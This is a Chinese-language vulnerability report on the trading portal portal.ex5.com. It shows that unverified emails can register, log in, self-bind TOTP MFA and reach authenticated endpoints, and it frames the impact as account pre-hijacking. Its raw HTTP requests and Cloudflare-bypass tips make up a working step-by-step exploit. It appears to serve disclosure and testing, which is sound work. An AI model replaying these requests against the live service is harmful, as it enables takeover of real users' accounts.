# EX5 Invest 交易门户：邮箱验证未强制 → 未验证邮箱即可用 + 自助绑 MFA + 认证 API 全放行

- 入口：`https://portal.ex5.com/api/v1/auth/register`
- 归类：auth-bypass（设计缺陷，非 CVE）
- 前置：目标可达（Cloudflare 前置）；任意自设口令；无需真实可控邮箱
- 关键口径：所有 POST/PATCH 带静态头 `X-Requested-With: ex5i`；会话 = `__Host-ivs` Cookie
  （HttpOnly / Max-Age=43200 / Path=/ / SameSite=strict / Secure，无 Domain）

## 复现步骤（原始请求，凭据已脱敏）

### 1. 注册任意邮箱 → 202 check_email

```http
POST /api/v1/auth/register HTTP/2
Host: portal.ex5.com
Content-Type: application/json
X-Requested-With: ex5i

{"email":"zz_test_9f3a@example.com","password":"<REDACTED>","accept_terms":true}
```

```http
HTTP/2 202
{"status":"check_email"}
```

观察：响应统一为 `check_email`，不校验邮箱能否收信，也不区分该邮箱是否已注册。
（该"不区分是否已存在"为当次探测的响应形态，未做多轮枚举对照。）

### 2. 邮箱未验证，仍可登录并拿到会话

```http
POST /api/v1/auth/login HTTP/2
Host: portal.ex5.com
Content-Type: application/json
X-Requested-With: ex5i

{"email":"zz_test_9f3a@example.com","password":"<REDACTED>"}
```

```http
HTTP/2 200
{"mfa":"setup"}
Set-Cookie: __Host-ivs=ivs__...; HttpOnly; Max-Age=43200; Path=/; SameSite=strict; Secure
```

关键：到这一步为止**没有**任何收信、点验证链接、输验证码的动作。

### 3. 未验证账户自助绑定 TOTP MFA

```http
POST /api/v1/auth/2fa/setup HTTP/2
Host: portal.ex5.com
Cookie: __Host-ivs=ivs__...
X-Requested-With: ex5i

{}
```

```http
HTTP/2 200
{"secret":"<REDACTED>","otpauth_uri":"otpauth://totp/EX5%20Invest:zz_test_9f3a%40example.com?secret=<REDACTED>..."}
```

本地计算 TOTP 后确认：

```http
POST /api/v1/auth/2fa/confirm HTTP/2
Host: portal.ex5.com
Cookie: __Host-ivs=ivs__...
Content-Type: application/json
X-Requested-With: ex5i

{"code":"<当前 TOTP>"}
```

```http
HTTP/2 200
{"status":"enabled","backup_codes":["<REDACTED>", "...共 8 个"]}
```

平台未要求先完成邮箱验证才允许绑定第二因素。

### 4. 判据：email_verified=false 与认证接口 200 同时成立

```http
GET /api/v1/me HTTP/2
Host: portal.ex5.com
Cookie: __Host-ivs=ivs__...
```

```http
HTTP/2 200
{"id":"ivr_01M6ESSP0YPDCGGC5YDEMP6P5P","email":"zz_test_9f3a@example.com",
 "email_verified":false,"two_factor":true,"kyc_status":"none"}
```

同会话其余认证接口同样 200：

| 端点 | 期望 |
|---|---|
| GET /api/v1/portfolio | 200（positions 数组可读） |
| GET /api/v1/reservations | 200 |
| GET /api/v1/payout-addresses | 200 |
| GET /api/v1/kyc | 200 |

## 判据

**成立**：`/api/v1/me` 返回 `email_verified:false` 的同时，`/portfolio` `/reservations`
`/payout-addresses` `/kyc` 等需登录接口全部 200 —— 说明邮箱验证只是状态位，未参与任何
访问控制判断。

**不成立**：未验证登录返回 403/402；或 `/me` 返回 email_verified=false 但业务接口 401/403；
或登录被强制重定向到邮箱验证页。

## 影响

1. **账户抢占 / pre-hijack**：用受害者或任意第三方邮箱抢注，绑定攻击者的口令与 MFA。
   受害者日后注册同一邮箱或走找回流程时，账户已被占位且 MFA 在攻击者手里。
2. **绕过平台宣称的邮箱验证门**：所有"已完成验证"才可用的功能面实际未设门禁。
3. 若后续邮箱找回/改密链路依赖该邮箱，可进一步扩大为持久接管（需另测，本条未验证）。

## 失败常见原因

- 漏带 `X-Requested-With: ex5i` → 403 或前端中间件错误页；
- Cloudflare 质询 → 需真实浏览器 UA / 可过盾出口；
- 口令不满足强度策略 → 400；
- TOTP 时钟偏差（±1 窗口）导致 confirm 失败；
- 跨域复用 `__Host-ivs` 被浏览器丢弃（该 cookie 无 Domain、Secure、SameSite=strict）。

## 测试注意

- 注册会真实落库，产生账号与备份码；测试后如有删除接口应清理。
- 不要对真实第三方邮箱做批量抢注，仅用 `example.com` 类保留域验证机制。
